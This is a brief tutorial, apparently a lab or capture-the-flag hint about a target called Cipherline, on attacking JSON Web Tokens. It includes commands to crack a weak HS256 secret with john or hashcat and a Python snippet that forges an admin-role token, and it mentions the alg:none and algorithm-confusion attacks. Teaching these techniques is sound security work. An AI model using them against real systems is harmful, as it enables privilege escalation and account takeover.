# JWT attacks

A JSON Web Token has three base64url parts: `header.payload.signature`. The signature proves
the server issued it. Attacks target how that signature is checked.

## Read it first
```
echo eyJ... | cut -d. -f2 | base64 -d 2>/dev/null ; echo
```
The payload shows claims like `{"user":"guest","role":"guest"}`. If you could change `role` to
`admin` and still have a valid signature, you would escalate.

## Weak HMAC secret (HS256)
HS256 signs with a shared secret. If that secret is weak or guessable, you can forge any token.
Crack it:

```
echo 'eyJ...<full token>' > jwt.txt
john --format=HMAC-SHA256 --wordlist=/usr/share/wordlists/rockyou.txt jwt.txt
# or: hashcat -m 16500 jwt.txt rockyou.txt
```

Once you know the secret, mint your own token with the claims you want. A few lines of Python:

```python
import jwt
print(jwt.encode({"user":"guest","role":"admin"}, "the_secret", algorithm="HS256"))
```

## Other classics
- **`alg: none`** — some libraries accept an unsigned token if the header says `none`.
- **Algorithm confusion** — signing an RS256 verifier's public key as an HS256 secret.

**Cipherline** uses a guessable HS256 secret.
